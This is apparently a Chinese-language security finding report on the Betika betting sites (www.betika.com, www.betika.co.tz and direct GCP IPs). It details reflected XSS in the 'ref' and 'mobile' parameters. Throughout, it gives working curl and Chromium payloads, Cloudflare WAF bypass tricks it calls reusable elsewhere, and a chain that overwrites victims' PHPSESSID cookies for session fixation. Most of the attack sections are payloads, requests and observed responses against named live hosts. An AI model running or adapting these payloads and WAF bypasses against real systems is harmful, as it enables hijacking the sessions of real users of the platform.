# Betika /lite 与 /et/lite：ref、mobile 参数反射型 XSS + CF WAF 绕过 + 同源覆写 PHPSESSID（会话固定串联）

## 0. 关系与覆盖面（先读，别重复造）
- 姊妹条目 `betika-lite-geo-cookie-bypass-and-phpsessid-fixation`：地域门禁 cookie 绕过、PHPSESSID 客户端可控且不轮换、尾斜杠 301 泄露 11002。
  该条已指出「要升级为账号接管，需另有一条能向受害者浏览器植入该域 cookie 的通道」——本条就是那条通道。
- 本条覆盖**三个面、同一套代码**：
  - A 面：`https://www.betika.com`（Cloudflare 前置，需 WAF 关键字绕过）
  - B 面：`https://www.betika.co.tz`（= `https://34.98.69.8`，同套代码另见 `https://34.120.123.91` / `betika.co.tz`）——GCP 外部 LB 直连，**不经 Cloudflare、无任何 WAF**，payload 原样落地。
  - C 面：ET 市场直连实例 `https://146.148.124.218`，路径前缀 `/et/lite`，响应头 `X-Instance: ba-pr-lite-1`，同样不经 Cloudflare，零 cookie 零登录即可打。**两个反射点**：`/et/lite/login` 的 `ref`、`/et/lite/verify` 的 `mobile`。
  B/C 面是无 WAF 环境下的干净判据，A 面用来证明 WAF 只是按签名拦、应用层从未编码。

## 1. 前置
1. 目标为遗留 PHP 前端，locale 路径族 `/lite/{cc}-{lang}`（A 面本例 en-ke；B 面直接用 `/lite/login`；C 面 `/et/lite/login` 与 `/et/lite/verify`）。
2. A 面**地域门禁只看客户端 cookie**：不带 cookie 时 `/lite/en-ke/login` 只返回 6443B 的封锁页，登录表单不渲染。
   必须带 `Cookie: btk-geo-country=KE; btk-lang-cn=en-ke; btkckie=1`（XFF / CF-Connecting-IP 无效）。
   等价判据：body 从 ~6443B 变 ~200KB 且含 `action="/lite/en-ke/login/authenticate"` 表单。
   B/C 面无门禁，仅需 `?ck=1`（页面引导脚本会自动追加，直接构造即可）。
3. 零账号、零登录态即可打（未登录页面也渲染 ref 隐藏域）。
4. 浏览器 UA 用正常 Chrome UA；本机有系统代理时用 `--noproxy '*'` 直连复核，避免代理改写/合成回包。

## 2. 反射点（B 面：无 WAF，最干净的定性）

servlet 把 `ref` 原样写进：
```html
<input type="hidden" name="ref" value="<ref 原值>">
```
请求（`curl --noproxy '*'`，TLS 直连 34.98.69.8 / www.betika.co.tz 均可）：
```bash
curl -sk --noproxy '*' -G \
  --data-urlencode 'ref="><svg onload=alert(1)>' \
  --data-urlencode 'ck=1' \
  https://www.betika.co.tz/lite/login -w '%{http_code} %{size_download}\n'
```
实测：`200 327347`
```html
<input type="hidden" name="ref" value=""><svg onload=alert(1)>">
```
基线对照 `ref=zzref1` → `value="zzref1"`；`ref=<script>alert(1)</script>` → `value="<script>alert(1)</script>"`。零编码、零过滤。

## 3. 执行验证（headless Chromium 断言，别只看反射）
```bash
/usr/bin/chromium-browser --headless=new --no-sandbox --disable-gpu \
  --no-proxy-server --ignore-certificate-errors --virtual-time-budget=8000 --export-dom \
  'https://www.betika.co.tz/lite/login?ref=%22%3E%3Csvg%20onload%3D%22document.title%3D%27XSS_PR00F_TZ_HOSTNAME%27%22%3E&ck=1' \
  | grep -o '<title>[^<]*</title>'
```
实测导出 DOM：`<title>XSS_PR00F_TZ_HOSTNAME</title>`（document.title 被 payload 改写 = JS 真执行）。
同法对 `https://34.98.69.8/...` → `XSS_PR00F_TZ`；`https://34.120.123.91/...` → `XSS_PR00F_TZ2`。

## 4. A 面：Cloudflare 拦截面与两条绕过
请求（`www.betika.com/lite/en-ke/login?ref=...`，带地域 cookie；`"` 闭合属性 → 注入带 onerror 的 img）：
```
GET /lite/en-ke/login?ref=x%22%3E%3Cimg%20src%3Dx%20onerror%3D%22self%5B%27docu%27%2B%27ment%27%5D%5B%27%5Cu0063ookie%27%5D%3D%27probe9%3D1%3Bpath%3D%2F%27%22%3E HTTP/2
Host: www.betika.com
Cookie: btk-geo-country=KE; btk-lang-cn=en-ke; btkckie=1
User-Agent: Mozilla/5.0 ... Chrome/120.0
```
实测回显（HTTP/2 200，202491 bytes）：
```html
<input type="hidden" name="ref" value="x"><img src=x onerror="self['docu'+'ment']['\u0063ookie']='probe9=1;path=/'">">
```

对照实测（同一 URL，只换 ref 内容）：

| 变体 | 结果 |
|---|---|
| `onmouseover=` / `alert(` / `document.cookie=` / `<script>` / `javascript:` | **403**，5944B CF 拦截页 |
| 拼接式 `self['docu'+'ment']['\u0063ookie']=` | **200**，直出 |
| `document.cookie` + `%0A` + `=`（整段属性值双引号包住） | **200**，直出 |
| `"><b>inj1</b>`（无 JS token，A 面） | **200**，202313B，body 同样出现 `value=""><b>inj1</b>"` |
| 同一 JS payload（`"><svg onload=alert(1)>`，A 面） | **403**，5944B「Attention Required! | Cloudflare」 |

换行绕过请求（注意 `%0A`）：
```
GET /lite/en-ke/login?ref=x%22%3E%3Cimg%20src%3Dx%20onerror%3D%22document.cookie%0A%3D%27probe9%3D1%3Bpath%3D%2F%27%22%3E HTTP/2
Host: www.betika.com
Cookie: btk-geo-country=KE; btk-lang-cn=en-ke; btkckie=1
```
回显（200，202433B）：`onerror="document.cookie\n='probe9=1;path=/'\"` —— JS 里换行后 `=` 仍是合法赋值，但正则不匹配 `document.cookie=` 连写。

绕过要点（可迁移到别的 CF WAF）：
1. 关键字拆字符串拼接：`self['docu'+'ment']['\u0063ookie']`（`\u0063` = c，避开 `document.cookie` 字面量）。
2. 赋值号前插 `%0A`（或 `\t`、`/**/`），属性值整体用双引号包住保证 JS 合法。
3. 事件处理器名用 `onerror` 本身没被拦，被拦的是 payload 里的敏感字符串。

## 5. 判据（三条同时成立）
1. 200 且 body 里出现**闭合后的原样标签**（`value="x"><img ...`），不是被实体化成 `&quot;` / `&lt;`。
2. 对照变体 403 且响应体是 5944B CF 拦截页，说明是 WAF 拦而非应用层过滤。
3. 无副作用探针在真实浏览器里断言成功（写 `probe=1` cookie，或改 `document.title` 后 `--export-dom` 取值）。

## 6. 串联会话固定（同源 cookie 覆写原语）
同源下把 `PHPSESSID` 覆写成验证者预设值（B/C 面可直接裸打，无需绕过）：
```
GET /lite/en-ke/login?ref=x%22%3E%3Cimg%20src%3Dx%20onerror%3D%22self%5B%27docu%27%2B%27ment%27%5D%5B%27%5Cu0063ookie%27%5D%3D%27PHPSESSID%3D<自拟ID>%3Bpath%3D%2F%27%22%3E HTTP/2
Host: www.betika.com
Cookie: btk-geo-country=KE; btk-lang-cn=en-ke; btkckie=1
```
实测 200（202537B）含 `onerror="self['docu'+'ment']['\u0063ookie']='PHPSESSID=...FIX...;path=/'"`
→ 受害者浏览器带着验证者指定的会话 ID 走。

配套服务端缺陷（姊妹条目已验证，此处只做复核口径）：
```
POST /lite/en-ke/betslip/add HTTP/2
Host: www.betika.com
Cookie: PHPSESSID=EEEEEEEEEEEEEEEEEEEEEEEEEE
Content-Type: application/x-www-form-urlencoded

match_id=910001&sub_type_id=1&pos=1
```
→ HTTP/2 201，**无 `Set-Cookie: PHPSESSID`**，响应 betslip 含本会话此前残留的 920001..980001；`x-host: ke-frontendui-11`，同 ID 跨实例共享。

B 面 cookie 属性佐证：`Set-Cookie: PHPSESSID=...; Max-Age=432000; path=/` —— 无 HttpOnly / Secure / SameSite，
故同源 JS `document.cookie` 可读可写；配合「服务端接受任意客户端 PHPSESSID 且不轮换」即完整植入链路。

**边界（勿夸大）**：登录成功后 PHPSESSID 是否轮换因缺真实账号未实测，故只宣称「会话固定植入链路成立」，不宣称「已验证账号接管」。

## 7. B 面无 WAF 面的资产归属判定
```bash
dig +short www.betika.co.tz     # → 34.98.69.8
dig +short betika.co.tz         # → 34.120.123.91
openssl s_client -connect 34.98.69.8:443 -servername www.betika.co.tz </dev/null 2>/dev/null \
  | openssl x509 -noout -subject -issuer
# subject=CN=www.betika.co.tz ; issuer=O=Google Trust Services,CN=WR3
```
issuer 是 Google Trust Services 而非 Cloudflare ⇒ GCP 外部 LB 直连，无 CF 前置 ⇒ 无 WAF，payload 不需任何变形。
此面同时是「应用层零输出编码」的独立证据：带 JS token 的载荷在 A 面 403、在 B 面 200 且真执行，说明 A 面的 403 完全来自 CF 签名匹配，应用自身从未编码。

## 8. 失败排查顺序
1. body 6443B 且无表单 → 没带地域 cookie（A 面），不是漏洞不存在。
2. 403 + 5944B → CF WAF 拦了 payload 关键字：换 `\u0063` 拼接或 `%0A` 赋值绕过；或直接改打 B/C 面（.co.tz / 直连 IP）。
3. 200 但 body 里 `&lt;img` / `&quot;` → 该 locale / 该参数被转义了（换 locale 或换参数），本条不适用。
4. 200 且标签原样但浏览器不弹 → 看是否有 CSP、是否 ref 落在被 JS 二次转义的 DOM 上下文。
5. 有系统代理时报错或回包异常 → `--noproxy '*'` 直连复核。
6. `--export-dom` 拿到的是空/原始 HTML → 加 `--virtual-time-budget=8000`，并确认没被 `--no-proxy-server` 之外的代理挡住。

## 9. C 面：ET 市场直连实例 146.148.124.218（/et/lite，X-Instance ba-pr-lite-1）

同套代码在 ET 市场以 `/et/lite` 前缀部署在 GCP LB 直连主机 `146.148.124.218`，响应头 `X-Instance: ba-pr-lite-1`，不经 Cloudflare，零 cookie / 零登录可打。

反射点一（login 的 ref，与 B 面同型）：
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36'
curl -sk --noproxy '*' -A "$UA" -D - -o x1.html \
  'https://146.148.124.218/et/lite/login?ref=%22%3E%3Cscript%3Ealert(6362)%3C%2Fscript%3E&ck=1'
```
实测：`HTTP/1.1 200 OK` / `Content-Type: text/html; charset=UTF-8` / 334112B，正文 idx≈218000：
```html
<input type="hidden" name="ref" value=""><script>alert(6362)</script>">
```

反射点二（verify 的 mobile，**第二反射点，证明整站模板缺输出编码而非单点**）：
```bash
curl -sk --noproxy '*' -A "$UA" -D - -o x2.html \
  'https://146.148.124.218/et/lite/verify?mobile=07%22%3E%3Cscript%3Ealert(6362)%3C%2Fscript%3E&ck=1'
```
实测：`200` / 331713B，正文：
```html
<input type="number" name="mobile" placeholder="07XX XXX XXX" value="07"><script>alert(6362)</script>">
```

干净对照：`?ref=` → `name="ref" value=""`；`?mobile=` → `value="07"`，说明插入点确由该参数控制。

证伪条件：若浏览器渲染时该段被 HTML 实体化（`&lt;script&gt;`）或响应 `Content-Type` 非 `text/html`，则不成立——实测为 `text/html` 且原样输出。

注意：必须 `--noproxy '*'` 直连。经平台记录代理时回包可能被合成/改写，会造成假阳性或假阴性。